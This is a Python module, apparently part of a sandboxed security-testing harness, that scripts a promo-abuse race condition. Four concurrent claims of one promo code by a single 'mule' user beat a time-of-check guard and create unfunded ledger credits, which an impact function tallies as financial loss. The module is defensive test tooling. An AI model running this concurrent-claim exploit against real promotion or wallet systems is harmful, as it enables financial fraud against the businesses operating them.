"""P3 — promo abuse / mule ring playbook (executor only).

The invariant this breaks, ``INV-LEDGER-ZERO``, is already checked by
``p1_refund_race._check_ledger_zero`` (it sums ``after["ledger"]``), so this
module registers **no** check — the seeded promo vuln simply perturbs the shared
ledger until that existing check fires. Imports contracts/proxy only, never oracle.
"""
from __future__ import annotations

import asyncio

from ..contracts import AttackPath, ImpactItem, ImpactKind
from ..proxy import SafetyProxy
from ._registry import register_attack, register_impact

BURST = 4   # concurrent claims by one identity — enough to beat the guard window


@register_attack("P3")
async def run_promo_abuse(proxy: SafetyProxy) -> tuple[AttackPath, dict, dict]:
    """P3 — promo-claim race: concurrent claims by ONE identity for ONE code beat
    the per-user / budget TOCTOU guard, each crediting a bonus with no matching
    funding debit, so the double-entry ledger no longer nets to zero."""
    await proxy.post("/admin/reset", json={}, action="reset sandbox")

    user, code = "mule_0", "WELCOME50"
    before = (await proxy.get("/state", action="observe state (before burst)")).json()
    await asyncio.gather(
        *(
            proxy.post(
                "/promo/claim",
                json={"user": user, "code": code},
                action=f"promo claim #{i + 1} (concurrent)",
            )
            for i in range(BURST)
        ),
        return_exceptions=True,
    )
    after = (await proxy.get("/state", action="observe state (after burst)")).json()

    path = AttackPath(
        id=f"promo-{code}-{user}",
        hops=list(proxy.steps),
        boundaries_crossed=["promo engine <-> wallet"],
    )
    return path, before, after


@register_impact("INV-LEDGER-ZERO")
def _impact_unfunded_promo(inv_id: str, state: dict) -> list[ImpactItem]:
    # Promo credits booked with no funding debit: money created from nothing.
    credits = [e for e in (state.get("ledger") or []) if str(e.get("entry", "")).startswith("promo:")]
    funded = {str(e.get("entry", "")).replace("promo_fund:", "promo:", 1)
              for e in (state.get("ledger") or []) if str(e.get("entry", "")).startswith("promo_fund:")}
    out = []
    for i, e in enumerate(credits):
        if e.get("entry") in funded:
            continue
        _, code, user = (str(e.get("entry")).split(":", 2) + ["", ""])[:3]
        out.append(ImpactItem(
            kind=ImpactKind.FINANCIAL_LOSS, amount_vnd=int(e.get("amount", 0)),
            asset_key=f"promo_credit:{i}:{code}:{user}", invariant_id=inv_id,
            entities={"users": [user]},
            detail=f"promo {code} credit with no matching funding debit",
        ))
    return out
